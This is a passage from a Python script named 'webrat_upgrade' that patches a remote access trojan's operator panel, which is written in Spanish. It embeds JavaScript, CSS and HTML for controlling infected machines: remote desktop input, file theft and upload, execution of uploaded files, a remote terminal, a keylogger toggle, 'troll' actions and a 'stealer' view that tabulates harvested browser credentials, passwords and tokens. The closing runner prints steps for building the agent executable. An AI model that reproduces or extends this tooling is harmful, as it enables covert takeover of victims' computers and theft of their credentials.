$("#ctrl").onclick = () => { ctrl = !ctrl; $("#ctrl").classList.toggle("acc", ctrl); scr.focus(); };
$("#fps").oninput = e => { fps = +e.target.value; $("#fpsv").textContent = fps; };
$("#q").oninput = e => { q = +e.target.value; $("#qv").textContent = q; };

scr.onmousemove = e => {
  if (!ctrl || !live) return;
  const r = scr.getBoundingClientRect();
  send({ t: "mouse", x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
};
scr.onmousedown = e => { if (ctrl && live) { send({ t: "click", b: e.button }); e.preventDefault(); } };
scr.oncontextmenu = e => e.preventDefault();
scr.onwheel = e => { if (ctrl && live) { send({ t: "wheel", d: e.deltaY > 0 ? -1 : 1 }); e.preventDefault(); } };
scr.onkeydown = e => {
  if (!ctrl || !live) return;
  e.preventDefault();
  if (e.key.length === 1) send({ t: "key", vk: e.key.toUpperCase().charCodeAt(0) });
  else if (e.key === "Enter") send({ t: "key", vk: 13 });
  else if (e.key === "Backspace") send({ t: "key", vk: 8 });
  else if (e.key === "Tab") send({ t: "key", vk: 9 });
  else if (e.key === "Escape") send({ t: "key", vk: 27 });
  else if (e.key === " ") send({ t: "key", vk: 32 });
  else if (e.key.startsWith("Arrow")) send({ t: "key", vk: { ArrowLeft: 37, ArrowUp: 38, ArrowRight: 39, ArrowDown: 40 }[e.key] });
};

// ---- tabs
$$(".rtab").forEach(b => b.onclick = () => {
  $$(".rtab").forEach(x => x.classList.remove("on"));
  $$(".pane").forEach(x => x.classList.remove("on"));
  b.classList.add("on");
  $("#p-" + b.dataset.tab).classList.add("on");
  if (b.dataset.tab === "log") log("info", "log abierto");
  if (b.dataset.tab === "files") loadFiles();
});

// ---- files
async function task(type, cmd) { return api(`/api/session/${SID}/task`, { method: "POST", body: JSON.stringify({ type, cmd }) }); }

async function loadFiles() {
  const p = $("#cwd").value || ".";
  await task("listdir", p);
  const rows = await api(`/api/session/${SID}/tasks`);
  const last = rows && rows.find(r => r.type === "listdir");
  const box = $("#flist"); box.innerHTML = "";
  if (!last) return;
  (last.output || "").split("\n").filter(Boolean).forEach(line => {
    const m = line.match(/^(\d{2}\/\d{2}\/\d{4})\s+(\d{2}:\d{2})\s+([\d,]+|<DIR>)\s+(.+)$/);
    const el = document.createElement("div");
    el.className = "fitem";
    const name = m ? m[4] : line;
    const size = m ? m[3] : "";
    el.innerHTML = `<span class="fname">${name}</span><span class="fsize">${size}</span>`;
    el.onclick = () => {
      const full = p.replace(/[\\/]+$/, "") + "\\" + name;
      if (size === "<DIR>") { $("#cwd").value = full; loadFiles(); }
      else { $("#cwd").value = p; api(`/api/session/${SID}/fetch`, { method: "POST", body: JSON.stringify({ path: full }) }); log("info", "pull " + full); }
    };
    el.oncontextmenu = async e => {
      e.preventDefault();
      const full = p.replace(/[\\/]+$/, "") + "\\" + name;
      if (confirm(`Ejecutar ${name}?`)) { await api(`/api/session/${SID}/exec`, { method: "POST", body: JSON.stringify({ path: full }) }); log("exec", full); }
    };
    box.appendChild(el);
  });
}
$("#go").onclick = loadFiles;
$("#up").onclick = () => { $("#cwd").value = $("#cwd").value.replace(/[\\/][^\\/]+$/, "") || "."; loadFiles(); };
$("#mkdir").onclick = async () => { const n = prompt("nombre carpeta"); if (n) { await task("mkdir", $("#cwd").value + "\\" + n); loadFiles(); } };
$("#pick").onclick = () => $("#ufile").click();
$("#ufile").onchange = async () => {
  const f = $("#ufile").files[0]; if (!f) return;
  const fd = new FormData(); fd.append("path", $("#upath").value); fd.append("file", f);
  const r = await fetch(`/api/session/${SID}/upload2`, { method: "POST", body: fd });
  const j = await r.json();
  log("upload", `${f.name} -> ${j.target} (${j.chunks} chunks)`);
  $("#cwd").value = j.target.replace(/[\\/][^\\/]+$/, "");
  loadFiles();
};
$("#runlast").onclick = async () => {
  const f = $("#ufile").files[0]; if (!f) return log("err", "nada subido");
  const p = ($("#upath").value || $("#cwd").value).replace(/[\\/]+$/, "") + "\\" + f.name;
  await api(`/api/session/${SID}/exec`, { method: "POST", body: JSON.stringify({ path: p }) });
  log("exec", p);
};
$("#pulls").onclick = async () => {
  const rows = await api(`/api/session/${SID}/files`) || [];
  $("#pullsbox").innerHTML = rows.map(r =>
    `<div class="fitem"><span class="fname">${r.name}</span><span class="fsize">${r.status}</span>` +
    (r.status === "done" ? `<a class="dl" href="/api/session/${SID}/file/${r.id}">↓</a>` : "") + `</div>`).join("");
};

// ---- terminal
$("#tform").onsubmit = async e => {
  e.preventDefault();
  const cmd = $("#tcmd").value.trim(); if (!cmd) return;
  $("#tcmd").value = "";
  const d = document.createElement("div"); d.className = "tl cmd"; d.textContent = "» " + cmd; $("#term").appendChild(d);
  await task($("#tsel").value, cmd);
  setTimeout(async () => {
    const rows = await api(`/api/session/${SID}/tasks`);
    const t = rows && rows[0];
    const o = document.createElement("div"); o.className = "tl out"; o.textContent = (t && t.output) || "(sin salida)";
    $("#term").appendChild(o); $("#term").scrollTop = 1e9;
  }, 1600);
};

// ---- stealer
$("#stealrun").onclick = async () => {
  $("#sstate").textContent = "recolectando…";
  await task("steal", "");
  setTimeout(async () => {
    const rows = await api(`/api/session/${SID}/steal`) || [];
    $("#sout").innerHTML = rows.map(d => {
      const items = (d.data && d.data.items) || [];
      const rowsHtml = items.slice(0, 200).map(i =>
        `<tr><td>${i.browser || i.app || ""}</td><td class="u">${i.url || i.host || ""}</td>` +
        `<td>${i.user || ""}</td><td class="p">${i.pass || i.value || i.token || ""}</td></tr>`).join("");
      return `<div class="card"><h3>${d.kind} <span>${items.length}</span></h3>` +
             `<table><tr><th>app</th><th>url</th><th>user</th><th>pass</th></tr>${rowsHtml}</table></div>`;
    }).join("");
    $("#sstate").textContent = "listo";
  }, 3000);
};

// ---- troll
$$("[data-a]").forEach(b => b.onclick = async () => {
  const body = { action: b.dataset.a };
  if (b.dataset.on !== undefined) body.on = b.dataset.on === "1";
  if (b.dataset.up !== undefined) body.up = b.dataset.up === "1";
  if (b.dataset.a === "open_url") body.url = $("#turl").value;
  if (b.dataset.a === "msgbox") body.text = $("#tmsg").value;
  if (b.dataset.a === "wallpaper") body.path = $("#twall").value;
  await api(`/api/session/${SID}/troll`, { method: "POST", body: JSON.stringify(body) });
  log("troll", b.dataset.a);
});
$$("[data-task]").forEach(b => b.onclick = () => task(b.dataset.task, ""));

// ---- keylog / poll
$("#klstart") && ($("#klstart").onclick = () => task("keylog_toggle", ""));
setInterval(async () => {
  const rows = await api(`/api/session/${SID}/tasks`);
  if (rows && rows[0]) {
    if (rows[0].type === "troll" || rows[0].type === "file_exec") $("#tout").textContent = rows[0].output || "";
  }
}, 4000);
'''

STYLE_CSS = r'''/* <<WU */
:root{--bg:#0a0c0f;--panel:#0e1116;--line:#1b2129;--fg:#d6dde6;--dim:#6b7784;--acc:#b6f24a;--red:#ff5f56}
*{box-sizing:border-box;margin:0;padding:0}
body{background:var(--bg);color:var(--fg);font:13px/1.45 ui-monospace,SFMono-Regular,Menlo,monospace;height:100vh;overflow:hidden}
.app{display:grid;grid-template-columns:52px 1fr;grid-template-rows:44px 1fr;height:100vh}
.rail{grid-row:1/3;background:var(--panel);border-right:1px solid var(--line);display:flex;flex-direction:column;align-items:center;padding:8px 0;gap:4px}
.brand{font-size:19px;color:var(--acc);text-decoration:none;margin-bottom:10px}
.rtab{width:36px;height:36px;border:0;background:none;color:var(--dim);font-size:15px;cursor:pointer;border-radius:7px}
.rtab:hover{background:#161c23;color:var(--fg)}.rtab.on{background:#1d2620;color:var(--acc)}
.grow{flex:1}
.bar{display:flex;align-items:center;justify-content:space-between;padding:0 14px;border-bottom:1px solid var(--line);background:var(--panel)}
.id b{color:#fff}.id span{color:var(--dim);margin-left:8px;font-size:11px}
.stat{font-size:11px;color:var(--dim);display:flex;gap:10px}.stat .ok{color:var(--acc)}
.body{position:relative;overflow:hidden}
.pane{display:none;position:absolute;inset:0;overflow:auto;padding:12px}
.pane.on{display:block}
.row{display:flex;gap:6px;margin-bottom:8px;flex-wrap:wrap}
.in{background:#0b0e12;border:1px solid var(--line);color:var(--fg);padding:7px 9px;border-radius:6px;font:inherit;flex:1;min-width:120px}
.in:focus{outline:0;border-color:#334}.sel{flex:0 0 110px}
.btn{background:#141a21;border:1px solid var(--line);color:var(--fg);padding:7px 11px;border-radius:6px;cursor:pointer;font:inherit;white-space:nowrap}
.btn:hover{background:#1b232c}.btn.acc{border-color:#3d5a24;color:var(--acc)}
.deskhead{display:flex;gap:8px;align-items:center;margin-bottom:10px;flex-wrap:wrap}
.sld{font-size:11px;color:var(--dim);display:flex;gap:5px;align-items:center}
.sld input{width:80px;accent-color:var(--acc)}.sld b{color:var(--fg);min-width:16px}
.hint{font-size:11px;color:var(--dim)}
#scr{width:100%;background:#05070a;border:1px solid var(--line);border-radius:8px;cursor:crosshair;display:block}
.flist{border:1px solid var(--line);border-radius:8px;overflow:hidden;margin-bottom:8px;max-height:44vh;overflow-y:auto}
.fitem{display:flex;justify-content:space-between;padding:6px 10px;border-bottom:1px solid #12171d;cursor:pointer;gap:10px}
.fitem:hover{background:#131920}.fname{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.fsize{color:var(--dim);font-size:11px;flex:0 0 auto}.dl{color:var(--acc);text-decoration:none}
.term{background:#07090c;border:1px solid var(--line);border-radius:8px;height:calc(100% - 46px);overflow:auto;padding:10px;font-size:12px;margin-bottom:8px}
.tl{white-space:pre-wrap;word-break:break-all;margin-bottom:4px}.tl.cmd{color:var(--acc)}.tl.out{color:#aab4bf}
.out{background:#07090c;border:1px solid var(--line);border-radius:8px;padding:10px;white-space:pre-wrap;word-break:break-all;max-height:38vh;overflow:auto;font-size:12px}
.troll{display:grid;grid-template-columns:repeat(auto-fill,minmax(150px,1fr));gap:6px;margin-bottom:12px}
.tb{background:#12181f;border:1px solid var(--line);color:var(--fg);padding:11px 8px;border-radius:7px;cursor:pointer;font:inherit;font-size:12px}
.tb:hover{border-color:var(--acc);color:var(--acc)}
.card{border:1px solid var(--line);border-radius:8px;margin-bottom:10px;overflow:hidden}
.card h3{padding:7px 10px;background:#10161c;font-size:12px;font-weight:600}.card h3 span{color:var(--acc);margin-left:6px}
table{width:100%;border-collapse:collapse;font-size:11px}
th{text-align:left;color:var(--dim);font-weight:500;padding:5px 8px;border-bottom:1px solid var(--line)}
td{padding:4px 8px;border-bottom:1px solid #10151b;word-break:break-all;max-width:280px}
td.u{color:#7fb2e0}td.p{color:var(--acc)}
.log{font-size:11px;display:flex;flex-direction:column;gap:2px}
.l{padding:2px 6px;border-left:2px solid var(--line)}.l.kl{border-color:#8a6cff;color:#c3b6ff}
.l.err{border-color:var(--red);color:#ffb3b0}.l.exec,.l.troll{border-color:var(--acc);color:var(--acc)}
.l.upload{border-color:#7fb2e0;color:#7fb2e0}
'''

DASH_HTML = '''<!doctype html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>webrat — sesiones</title>
<link rel="stylesheet" href="/static/style.css"></head><body>
<div style="padding:20px;max-width:1100px;margin:0 auto">
<h1 style="font-size:17px;margin-bottom:4px">Sesiones</h1>
<p class="hint" style="margin-bottom:16px">ordenadas por último contacto · {{ sessions|length }} activas</p>
{% for s in sessions %}
<a class="fitem" href="/panel/{{ s.id }}" style="text-decoration:none;color:inherit;border:1px solid var(--line);border-radius:8px;margin-bottom:6px">
  <span><b style="color:#fff">{{ s.hostname or 'unknown' }}</b> <span class="hint">{{ s.username }} · {{ s.os_name }} · {{ s.ip }}</span></span>
  <span class="fsize">{{ s.last_seen.strftime('%H:%M:%S') if s.last_seen else '' }}</span></a>
{% else %}<p class="hint">sin sesiones</p>{% endfor %}
</div></body></html>'''

LOGIN_HTML = '''<!doctype html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>webrat — login</title>
<link rel="stylesheet" href="/static/style.css"></head>
<body style="display:grid;place-items:center;height:100vh">
<form method="post" action="/login" style="width:300px">
  <div class="brand" style="text-align:center;font-size:26px;margin-bottom:14px">◈</div>
  <input class="in" name="username" placeholder="usuario" style="width:100%;margin-bottom:8px" autofocus>
  <input class="in" name="password" type="password" placeholder="contraseña" style="width:100%;margin-bottom:10px">
  <button class="btn acc" style="width:100%">entrar</button>
  {% if error %}<p class="hint" style="color:var(--red);margin-top:8px">credenciales inválidas</p>{% endif %}
</form></body></html>'''

def write_ui():
    write("app/templates/session.html", SESSION_HTML, force=True)
    write("app/templates/dashboard.html", DASH_HTML, force=True)
    write("app/templates/login.html", LOGIN_HTML, force=True)
    write("app/static/app.js", APP_JS, force=True)
    write("app/static/style.css", STYLE_CSS, force=True)

def patch_reqs():
    p = ROOT / "requirements.txt"
    add = []
    cur = p.read_text() if p.is_file() else ""
    for line in ("pycryptodome", "mss", "Pillow", "websocket-client"):
        if line.lower() not in cur.lower(): add.append(line)
    if add:
        p.write_text(cur.rstrip() + "\n# <<WU\n" + "\n".join(add) + "\n")
        print("  [+] requirements.txt")

# ------------------------------------------------------------------- runner
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--apply", action="store_true")
    ap.add_argument("--check", action="store_true")
    a = ap.parse_args()
    sanity()
    print("webrat_upgrade — diagnóstico")
    for f in REQUIRED: print(f"  [ok] {f}")
    if a.check or not a.apply:
        print("\n(sin --apply no se escribe nada)")
        return
    backup()
    patch_db(); patch_main(); write_agent_modules(); patch_agent(); write_ui(); patch_reqs()
    print("\nListo. Siguiente:")
    print("  pip install -r requirements.txt -r agent/requirements.txt")
    print("  uvicorn app.main:app --reload")
    print("  agent: python build_exe.py <URL> <TOKEN>")
    print(f"  rollback: cp -r {BK}/* .")

if __name__ == "__main__":
    main()